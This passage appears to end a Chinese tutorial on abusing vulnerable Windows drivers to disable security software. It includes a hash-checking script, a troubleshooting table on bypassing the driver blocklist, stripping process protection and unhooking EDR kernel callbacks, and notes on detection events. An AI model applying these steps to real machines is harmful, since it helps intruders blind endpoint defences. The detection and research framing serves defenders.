            sha = hashlib.sha256(blob).hexdigest()
            hit = known.get(sha)
            if info is None:
                print(f"BAD  {path}  sha={sha[:16]}  (no valid PE)")
                continue
            print(f"{'HIT' if hit else 'OK '}  {path}\n     sha256={sha}\n"
                  f"     timestamp=0x{info['ts']:08x}  cert_dir_off={info['cert_off']} "
                  f"len={info['cert_len']}  sections={info['nsec']}\n"
                  f"     {'known: ' + hit if hit else ''}")

if __name__ == "__main__":
    main()
```

判读要点：`cert_dir_off` 非 0 只说明有签名表，不说明签名有效（需 `sigcheck -a` 或 `Get-AuthenticodeSignature` 二次确认）；`timestamp` 落在 2010 年之前的驱动基本可判为老版本，是 VDBL 哈希规则之外的常见突破口。

## 易错点与验证

| 易错点 | 现象 | 验证方法 |
| --- | --- | --- |
| 以为管理员就自动有 `SeLoadDriverPrivilege` | `NtLoadDriver` 返回 `0xC0000061` | `whoami /priv` 看该项是否 Disabled；启用后再 `sc start` 复验 |
| `ImagePath` 写裸路径 | `sc start` 报 `ERROR_FILE_NOT_FOUND (2)` | 改成 `\??\C:\...` 或 `\SystemRoot\...`，`sc qc` 确认写入值 |
| 把 VDBL 当成签名校验 | 换了签名有效的驱动仍报 577 | `CiTool -lp -json` 看策略；把驱动哈希与 loldrivers 清单比对 |
| 用 Win10 的 PsProtection 偏移打 Win11 | 写完无效果，`OpenProcess` 仍拒绝 | `dt nt!_EPROCESS PsProtection` 在目标符号上核对；先用只读原语验证读到的是 0x01/0x02 而非随机值 |
| 直接改 `PspCreateProcessNotifyRoutine` 数组头 | 几分钟内 `KERNEL_SECURITY_CHECK_FAILURE` | 改 `EX_CALLBACK->Routine` 或回调函数体，不要动数组指针；改完用 `!pcr`/PatchGuard 日志核对 |
| `sc delete` 前没停驱动 | 返回 `1072`，服务键仍在 | 先 `sc stop` 再 `sc delete`，最后查 `reg query` 与 `fltmc` 残留 |
| 只看 `driverquery` 就判断清理完成 | `fltmc filters` 里仍有残留实例 | 三个视角同时查：`driverquery /v`、`fltmc filters`、`WinObj` 的 `\Device` |
| 忘了 7045 只在 SCM 路径产生 | 日志里查不到安装记录，误判"无痕迹" | 直连 `NtLoadDriver` 时改查 4697、Sysmon 6、注册表键创建时间 |
| 用 `METHOD_BUFFERED` 判定驱动安全 | 误判漏掉缓冲区长度未校验的写原语 | 看 `SystemBuffer` 是否直接当结构体用；构造超长输入看是否越界 |

## 进阶方向

1. **内核结构偏移自动化**：读 `ntoskrnl` 的 PDB（微软符号服务器公开），用 `dbghelp` 或 `pdbparse` 解析 `_EPROCESS` 字段偏移，替代硬编码表。这是把 BYOVD 从"按教程打"变成"按 build 打"的关键。
2. **HVCI 兼容性判定**：读 HLK 的 Hypervisor Code Integrity Readiness 测试项，理解哪些 API 在 HVCI 下不可用（动态内存改执行、`MmMapIoSpace` 映射代码页）。往这深挖能解释为什么很多老驱动在 Win11 上"能加载但一用就蓝"。
3. **WDAC 策略结构**：拆 `SiPolicy.p7b` 的 XML 源（`ConvertFrom-CIPolicy`），理解 FileRule 的哈希/签名者/文件名三种匹配优先级，判断换版本能否绕过 VDBL。
4. **内核回调的注册面**：把 `PsSet*NotifyRoutine`、`ObRegisterCallbacks`、`CmRegisterCallbackEx`、`FltRegisterFilter` 四类注册点整理成表，对照 EDR 产品文档判断它用哪一层，决定摘哪一个。
5. **检测工程视角**：读 Sysmon 6 与 7045 的字段定义，设计一条"驱动加载 + 服务安装 + EDR 进程终止"三事件关联规则，理解防守方怎么把这条路堵死。

## 参考来源

- [LOLDrivers — Living Off The Land Drivers](https://www.loldrivers.io/) （访问于 2026-12-13）
- [magicsword-io/LOLDrivers（GitHub 数据仓库）](https://github.com/magicsword-io/LOLDrivers) （访问于 2026-12-13）
- [Microsoft recommended driver block rules](https://learn.microsoft.com/en-us/windows/security/application-security/application-control/app-control-for-business/design/microsoft-recommended-driver-block-rules) （访问于 2026-12-13）
- [Enable virtualization-based protection of code integrity（HVCI）](https://learn.microsoft.com/en-us/windows/security/hardware-security/enable-virtualization-based-protection-of-code-integrity) （访问于 2026-12-13）
- [App Control for Business event ID definitions（3004/3033/3077/3099）](https://learn.microsoft.com/en-us/windows/security/application-security/application-control/app-control-for-business/operations/event-id-definitions) （访问于 2026-12-13）
- [Sysmon — Sysinternals（事件 6 DriverLoad 定义）](https://learn.microsoft.com/en-us/sysinternals/downloads/sysmon) （访问于 2026-12-13）
- [hfiref0x/KDU — Kernel Driver Utility](https://github.com/hfiref0x/KDU) （访问于 2026-12-13）
- [CISA Known Exploited Vulnerabilities Catalog](https://www.cisa.gov/known-exploited-vulnerabilities-catalog) （访问于 2026-12-13）
